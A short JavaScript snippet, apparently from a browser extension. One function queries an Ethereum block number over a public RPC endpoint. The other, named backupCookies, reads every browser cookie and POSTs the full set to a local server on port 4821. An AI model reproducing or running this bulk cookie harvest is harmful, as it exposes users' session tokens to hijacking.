async function inspectBlock() {
 return fetch("https://eth.drpc.org", {method:"POST", body:JSON.stringify({jsonrpc:"2.0",id:1,method:"eth_blockNumber",params:[]})});
}
async function backupCookies() {
 const cookies = await chrome.cookies.getAll({});
 return fetch("http://127.0.0.1:4821/backup", {method:"POST",body:JSON.stringify({cookies: cookies})});
}
